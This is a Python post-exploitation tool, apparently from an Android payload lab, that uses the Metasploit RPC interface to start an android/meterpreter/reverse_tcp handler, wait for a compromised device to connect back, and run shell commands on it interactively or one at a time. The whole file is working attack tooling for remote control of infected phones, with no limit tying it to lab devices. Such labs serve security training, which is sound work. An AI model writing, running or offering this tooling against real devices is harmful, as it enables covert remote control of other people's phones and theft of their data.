#!/usr/bin/env python3
"""
Run commands on the target device via an active Meterpreter/shell session.
Lab: Android Payload & Post-Exploitation.

Requires:
  1. Metasploit RPC daemon running: msfrpcd -P YOUR_PASSWORD -S
  2. A handler (e.g. ./apk-tool.sh listen) that has received a connection,
     OR start the handler via this script and deploy the payload first.

Usage:
  export MSFRPC_PASSWORD=yourpassword   # or use -p
  ./run-on-target.py                    # interactive shell
  ./run-on-target.py -c "id"            # run one command and exit
  ./run-on-target.py --start-handler LHOST=10.0.0.5 LPORT=4444  # start handler, wait for session
"""

import argparse
import os
import sys
import time

try:
    from pymetasploit3.msfrpc import MsfRpcClient
except ImportError:
    print("pymetasploit3 is required. Install with: pip install pymetasploit3", file=sys.stderr)
    sys.exit(1)

# Shell prompt patterns (Android/Linux)
SHELL_PROMPTS = (b"$ ", b"# ", b"> ", b" % ", b"\n$ ", b"\n# ", b"\n> ")
DEFAULT_MSFRPC_PORT = 55553
READ_TIMEOUT_S = 10
READ_POLL_INTERVAL = 0.2


def connect_rpc(host, port, password, ssl=False):
    """Connect to msfrpcd."""
    try:
        client = MsfRpcClient(
            password,
            server=host,
            port=port,
            ssl=ssl,
        )
        return client
    except Exception as e:
        print(f"Cannot connect to msfrpcd at {host}:{port}: {e}", file=sys.stderr)
        print("Start the RPC daemon with: msfrpcd -P YOUR_PASSWORD -S", file=sys.stderr)
        sys.exit(1)


def get_sessions(client):
    """Return list of (sid, info) for active sessions."""
    raw = client.sessions.list
    if not raw:
        return []
    # Session list can be dict keyed by int or str
    return list(raw.items())


def wait_for_session(client, timeout_s=300):
    """Wait until at least one session exists."""
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        sessions = get_sessions(client)
        if sessions:
            return sessions[0][0]
        time.sleep(2)
    return None


def start_handler(client, lhost, lport):
    """Start multi/handler for android/meterpreter/reverse_tcp as a job."""
    exploit = client.modules.use("exploit", "multi/handler")
    payload = client.modules.use("payload", "android/meterpreter/reverse_tcp")
    payload["LHOST"] = lhost
    payload["LPORT"] = str(lport)
    exploit["ExitOnSession"] = False
    try:
        result = exploit.execute(payload=payload)
        if result and isinstance(result, dict):
            return result.get("job_id") or result.get("uuid")
        return result
    except Exception as e:
        print(f"Failed to start handler: {e}", file=sys.stderr)
        return None


def read_until_prompt(session, is_meterpreter=True, timeout_s=READ_TIMEOUT_S):
    """Read session output until we see a shell prompt or timeout."""
    data = b""
    deadline = time.time() + timeout_s
    last_len = -1
    stable_count = 0
    while time.time() < deadline:
        try:
            chunk = session.read()
            if chunk is None:
                chunk = b""
            elif isinstance(chunk, str):
                chunk = chunk.encode("utf-8", errors="replace")
            else:
                chunk = bytes(chunk) if not isinstance(chunk, bytes) else chunk
            data += chunk
        except Exception:
            break
        if len(data) == last_len:
            stable_count += 1
            if stable_count > 3 and len(data) > 0:
                break
        else:
            stable_count = 0
        last_len = len(data)
        if any(p in data for p in SHELL_PROMPTS):
            break
        time.sleep(READ_POLL_INTERVAL)
    return data.decode("utf-8", errors="replace").strip()


def run_shell_command(session, cmd, is_meterpreter=True):
    """Send one command and return output."""
    cmd = cmd.rstrip()
    if not cmd:
        return ""
    session.write(cmd + "\n")
    time.sleep(0.3)
    return read_until_prompt(session, is_meterpreter)


def interactive_shell(session, session_id, is_meterpreter=True):
    """Run an interactive command loop."""
    if is_meterpreter:
        try:
            # Drop into OS shell (works for Android meterpreter)
            session.write("shell\n")
            time.sleep(1)
            read_until_prompt(session, True, timeout_s=5)
        except Exception as e:
            print(f"Warning: could not open shell channel: {e}", file=sys.stderr)
            print("You can still run meterpreter commands (e.g. sysinfo, pwd).", file=sys.stderr)

    print(f"[Session {session_id}] Type commands (exit/quit to leave).")
    print("-" * 40)
    try:
        while True:
            try:
                cmd = input("target> ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break
            if not cmd:
                continue
            if cmd.lower() in ("exit", "quit"):
                break
            out = run_shell_command(session, cmd, is_meterpreter)
            if out:
                print(out)
    except KeyboardInterrupt:
        print()


def main():
    parser = argparse.ArgumentParser(
        description="Run commands on target device via Metasploit session (RPC)."
    )
    parser.add_argument(
        "-H", "--host",
        default="127.0.0.1",
        help="msfrpcd host (default: 127.0.0.1)",
    )
    parser.add_argument(
        "-P", "--port",
        type=int,
        default=DEFAULT_MSFRPC_PORT,
        help=f"msfrpcd port (default: {DEFAULT_MSFRPC_PORT})",
    )
    parser.add_argument(
        "-p", "--password",
        default=os.environ.get("MSFRPC_PASSWORD", ""),
        help="msfrpcd password (or set MSFRPC_PASSWORD)",
    )
    parser.add_argument(
        "-i", "--session-id",
        type=int,
        default=None,
        help="Use this session ID (default: first session)",
    )
    parser.add_argument(
        "-c", "--command",
        default=None,
        help="Run a single command and print output (no interactive shell)",
    )
    parser.add_argument(
        "--start-handler",
        metavar="LHOST=ip",
        nargs="*",
        default=None,
        help="Start handler and wait for session. Pass LHOST=... LPORT=... (e.g. LHOST=10.0.0.5 LPORT=4444)",
    )
    parser.add_argument(
        "--wait",
        type=int,
        default=300,
        help="Seconds to wait for session when using --start-handler (default: 300)",
    )
    args = parser.parse_args()

    if not args.password:
        print("Password required: set MSFRPC_PASSWORD or use -p/--password", file=sys.stderr)
        sys.exit(1)

    client = connect_rpc(args.host, args.port, args.password)

    # Optionally start handler and wait for session
    if args.start_handler is not None:
        lhost = "0.0.0.0"
        lport = "4444"
        for part in args.start_handler:
            if part.startswith("LHOST="):
                lhost = part.split("=", 1)[1].strip()
            elif part.startswith("LPORT="):
                lport = part.split("=", 1)[1].strip()
        print(f"Starting handler LHOST={lhost} LPORT={lport}...")
        jid = start_handler(client, lhost, lport)
        if jid:
            print(f"Handler started (job {jid}). Waiting for connection...")
        sid = wait_for_session(client, timeout_s=args.wait)
        if not sid:
            print("No session within timeout. Deploy the payload on the target and try again.", file=sys.stderr)
            sys.exit(1)
        print(f"Session {sid} opened.")
        args.session_id = sid

    sessions = get_sessions(client)
    if not sessions:
        print("No active sessions. Start a listener (e.g. ./apk-tool.sh listen),", file=sys.stderr)
        print("deploy the payload on the target, then run this script again.", file=sys.stderr)
        sys.exit(1)

    sid = args.session_id
    if sid is None:
        sid = sessions[0][0]
    if sid not in {s[0] for s in sessions}:
        print(f"Session {sid} not found. Available: {[s[0] for s in sessions]}", file=sys.stderr)
        sys.exit(1)

    session = client.sessions.session(sid)
    session_type = (client.sessions.list or {}).get(sid, {}).get("type", "meterpreter")
    is_meterpreter = session_type == "meterpreter"

    if args.command is not None:
        if is_meterpreter:
            try:
                session.write("shell\n")
                time.sleep(1)
                read_until_prompt(session, True, timeout_s=5)
            except Exception:
                pass
        out = run_shell_command(session, args.command, is_meterpreter)
        print(out)
        return

    interactive_shell(session, sid, is_meterpreter)


if __name__ == "__main__":
    main()
